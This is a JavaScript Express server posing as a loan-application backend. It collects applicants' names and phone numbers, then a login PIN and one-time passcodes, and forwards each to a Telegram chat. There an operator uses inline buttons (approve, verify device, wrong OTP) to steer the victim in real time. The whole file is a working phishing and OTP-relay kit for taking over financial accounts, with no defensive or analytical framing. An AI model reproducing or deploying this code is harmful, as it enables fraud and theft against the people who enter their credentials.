‎require('dotenv').config();
‎const express = require('express');
‎const cors = require('cors');
‎const axios = require('axios');
‎
‎const app = express();
‎app.use(cors());
‎app.use(express.json());
‎
‎const PORT = process.env.PORT || 3000;
‎const TELEGRAM_BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
‎const TELEGRAM_CHAT_ID = process.env.TELEGRAM_CHAT_ID;
‎
‎// Store sessions and their statuses
‎const sessions = {};
‎
‎// Serve static files
‎app.use(express.static('public'));
‎
‎// Submit personal information
‎app.post('/api/submit-personal-info', async (req, res) => {
‎    const { sessionId, firstName, lastName, phone, loanAmount, loanPurpose } = req.body;
‎
‎    // Store session data
‎    sessions[sessionId] = {
‎        stage: 'personal_info',
‎        status: 'PENDING',
‎        firstName,
‎        lastName,
‎        phone,
‎        loanAmount,
‎        loanPurpose,
‎        timestamp: new Date()
‎    };
‎
‎    try {
‎        // Send to Telegram bot
‎        const message = `
‎🔔 <b>NEW LOAN APPLICATION</b>
‎
‎<b>Applicant:</b> ${firstName} ${lastName}
‎<b>Phone:</b> ${phone}
‎<b>Loan Amount:</b> P ${loanAmount.toLocaleString()}
‎<b>Purpose:</b> ${loanPurpose}
‎
‎<b>Session ID:</b> ${sessionId}
‎        `;
‎
‎        await sendTelegramMessage(message, sessionId, 'personal_info');
‎
‎        res.json({ success: true, message: 'Information submitted. Waiting for approval...' });
‎    } catch (error) {
‎        console.error('Error:', error);
‎        res.status(500).json({ success: false, message: 'Error submitting information' });
‎    }
‎});
‎
‎// Submit login
‎app.post('/api/submit-login', async (req, res) => {
‎    const { sessionId, phone, pin } = req.body;
‎
‎    if (!sessions[sessionId]) {
‎        return res.status(400).json({ success: false, message: 'Invalid session' });
‎    }
‎
‎    sessions[sessionId].stage = 'login';
‎    sessions[sessionId].status = 'PENDING';
‎    sessions[sessionId].loginPhone = phone;
‎    sessions[sessionId].loginPin = pin;
‎
‎    try {
‎        const message = `
‎🔐 <b>LOGIN VERIFICATION</b>
‎
‎<b>Phone:</b> ${phone}
‎<b>PIN:</b> ${pin}
‎
‎<b>Session ID:</b> ${sessionId}
‎
‎Please verify if this login is valid.
‎        `;
‎
‎        await sendTelegramMessage(message, sessionId, 'login');
‎
‎        res.json({ success: true, message: 'Login submitted. Waiting for verification...' });
‎    } catch (error) {
‎        console.error('Error:', error);
‎        res.status(500).json({ success: false, message: 'Error submitting login' });
‎    }
‎});
‎
‎// Submit OTP
‎app.post('/api/submit-otp', async (req, res) => {
‎    const { sessionId, otp } = req.body;
‎
‎    if (!sessions[sessionId]) {
‎        return res.status(400).json({ success: false, message: 'Invalid session' });
‎    }
‎
‎    sessions[sessionId].stage = 'otp';
‎    sessions[sessionId].status = 'PENDING';
‎    sessions[sessionId].otp = otp;
‎
‎    try {
‎        const sessionData = sessions[sessionId];
‎        const message = `
‎✔️ <b>OTP VERIFICATION</b>
‎
‎<b>Phone:</b> ${sessionData.loginPhone}
‎<b>OTP Submitted:</b> ${otp}
‎
‎<b>Session ID:</b> ${sessionId}
‎
‎Please verify if the OTP is correct.
‎        `;
‎
‎        await sendTelegramMessage(message, sessionId, 'otp');
‎
‎        res.json({ success: true, message: 'OTP submitted. Waiting for verification...' });
‎    } catch (error) {
‎        console.error('Error:', error);
‎        res.status(500).json({ success: false, message: 'Error submitting OTP' });
‎    }
‎});
‎
‎// Check status
‎app.get('/api/check-status', (req, res) => {
‎    const { sessionId, stage } = req.query;
‎
‎    if (!sessions[sessionId]) {
‎        return res.json({ status: 'UNKNOWN' });
‎    }
‎
‎    const session = sessions[sessionId];
‎    res.json({ status: session.status, data: session });
‎});
‎
‎// Telegram webhook
‎app.post('/telegram-webhook', async (req, res) => {
‎    try {
‎        const update = req.body;
‎
‎        if (!update.callback_query) {
‎            return res.sendStatus(200);
‎        }
‎
‎        const callbackQuery = update.callback_query;
‎        const data = callbackQuery.data;
‎        const messageId = callbackQuery.message.message_id;
‎
‎        // Parse callback data
‎        const [action, sessionId] = data.split(':');
‎
‎        if (!sessions[sessionId]) {
‎            return res.sendStatus(200);
‎        }
‎
‎        // Update session status
‎        if (action === 'APPROVE') {
‎            sessions[sessionId].status = 'APPROVED';
‎        } else if (action === 'DENY') {
‎            sessions[sessionId].status = 'DENIED';
‎        } else if (action === 'VERIFY_DEVICE') {
‎            sessions[sessionId].status = 'VERIFY_DEVICE';
‎        } else if (action === 'WRONG_OTP') {
‎            sessions[sessionId].status = 'WRONG_OTP';
‎        } else if (action === 'REQUEST_OTP') {
‎            sessions[sessionId].status = 'REQUEST_OTP';
‎        }
‎
‎        // Edit the message to show the decision
‎        await editTelegramMessage(messageId, `Decision: ${action}`, callbackQuery.from.id);
‎
‎        res.sendStatus(200);
‎    } catch (error) {
‎        console.error('Webhook error:', error);
‎        res.sendStatus(500);
‎    }
‎});
‎
‎async function sendTelegramMessage(message, sessionId, stage) {
‎    const keyboard = {
‎        inline_keyboard: []
‎    };
‎
‎    if (stage === 'personal_info') {
‎        keyboard.inline_keyboard = [
‎            [
‎                { text: '✅ APPROVE', callback_data: `APPROVE:${sessionId}` },
‎                { text: '❌ DENY', callback_data: `DENY:${sessionId}` }
‎            ]
‎        ];
‎    } else if (stage === 'login') {
‎        keyboard.inline_keyboard = [
‎            [
‎                { text: '✅ APPROVE', callback_data: `APPROVE:${sessionId}` },
‎                { text: '⚠️ VERIFY DEVICE', callback_data: `VERIFY_DEVICE:${sessionId}` }
‎            ],
‎            [
‎                { text: '❌ DENY', callback_data: `DENY:${sessionId}` }
‎            ]
‎        ];
‎    } else if (stage === 'otp') {
‎        keyboard.inline_keyboard = [
‎            [
‎                { text: '✅ APPROVE', callback_data: `APPROVE:${sessionId}` },
‎                { text: '❌ WRONG OTP', callback_data: `WRONG_OTP:${sessionId}` }
‎            ]
‎        ];
‎    }
‎
‎    try {
‎        await axios.post(`https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`, {
‎            chat_id: TELEGRAM_CHAT_ID,
‎            text: message,
‎            parse_mode: 'HTML',
‎            reply_markup: keyboard
‎        });
‎    } catch (error) {
‎        console.error('Error sending Telegram message:', error);
‎        throw error;
‎    }
‎}
‎
‎async function editTelegramMessage(messageId, text, chatId) {
‎    try {
‎        await axios.post(`https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/editMessageText`, {
‎            chat_id: chatId,
‎            message_id: messageId,
‎            text: text
‎        });
‎    } catch (error) {
‎        console.error('Error editing Telegram message:', error);
‎    }
‎}
‎
‎app.listen(PORT, () => {
‎    console.log(`Server running on port ${PORT}`);
‎    console.log(`Telegram webhook ready at /telegram-webhook`);
‎});
‎
